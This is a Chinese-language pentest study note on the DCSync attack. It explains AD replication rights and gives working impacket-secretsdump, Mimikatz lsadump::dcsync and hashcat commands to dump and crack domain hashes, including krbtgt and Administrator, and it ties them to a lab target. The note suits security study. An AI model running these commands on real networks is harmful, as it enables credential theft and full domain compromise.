# 💥 網域控制器同步憑證導出 (dcsync)

本文件說明在 Active Directory 環境中，利用 DRSUAPI 協定模擬網域控制器向 DC 發起憑證同步，以遠端導出全域或指定使用者密碼雜湊值（DCSync 攻擊）的原理與實務技巧。

---

## 🔍 漏洞成因與原理

在多台網域控制器 (Domain Controller) 運作的 AD 架構中，各 DC 之間必須定期同步目錄物件與安全憑證。此同步過程依賴 **目錄複製服務遠端通訊協定 (MS-DRSR / DRSUAPI)**。

當一個帳戶具備以下目錄服務複寫權限（Replication Rights）時：
1. `DS-Replication-Get-Changes` (目錄複寫同步)
2. `DS-Replication-Get-Changes-All` (目錄複寫所有密碼資料)
3. 或隸屬於預設擁有該權限的高特權群組：`Domain Admins`、`Enterprise Admins`、`Administrators`

攻擊者無須在網域控制器上執行程式或注入記憶體，**只需自網域任一台連網電腦發送 RPC 請求**，假冒成合法 DC 要求同步指定物件的資料，即可直接提取任意網域帳戶（包括 `krbtgt`、`Administrator`）的當前 NTLM Hash、歷程 Hash 與 Kerberos 加密金鑰。

---

## 🛠️ 常見利用與繞過技巧

### 1. 使用 Impacket secretsdump 遠端同步 (Kali 攻擊機)
在具備 Domain Admins 憑證或已獲取 DCSync 權限時，使用 `impacket-secretsdump`：
```bash
# 1. 僅同步導出指定使用者憑證 (-just-dc-user)
impacket-secretsdump -just-dc-user dave <DOMAIN>/<admin_user>:'<password>'@<DC_IP>

# 2. 導出全網域所有帳戶密碼 Hash (包含 krbtgt 用於製作黃金票據)
impacket-secretsdump -just-dc <DOMAIN>/<admin_user>:'<password>'@<DC_IP>

# 3. 使用 Pass-the-Hash 方式發起 DCSync
impacket-secretsdump -hashes :<NTLM_HASH> <DOMAIN>/<admin_user>@<DC_IP>
```

### 2. 使用 Mimikatz 本地執行 DCSync (Windows 終端)
以具備同步權限之使用者身分登入後，於 Mimikatz 執行：
```powershell
# 同步導出指定使用者 (如 dave) 的憑證
lsadump::dcsync /domain:corp.com /user:corp\dave

# 同步導出網域 Administrator 的憑證
lsadump::dcsync /domain:corp.com /user:corp\Administrator

# 導出 krbtgt 帳號憑證
lsadump::dcsync /domain:corp.com /user:corp\krbtgt
```

### 3. 離線破解匯出之 NTLM Hash
DCSync 匯出的雜湊值為標準 NTLM Hash，可配合 `hashcat` 模式 `1000` 進行暴力破解：
```bash
hashcat -m 1000 hashes.dcsync /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule --force
```

---

# 實戰關聯
*   **靶機應用實例**：
    *   [[Windows Active Directory 驗證]]（取得具備 `Domain Admins` 權限的帳戶 `jeffadmin` 後，使用 `impacket-secretsdump` 配合 `-just-dc-user` 與 Mimikatz `lsadump::dcsync` 遠端導出 `dave` 與 `Administrator` 的 NTLM 雜湊值，成功掌握全域最高控制權）。
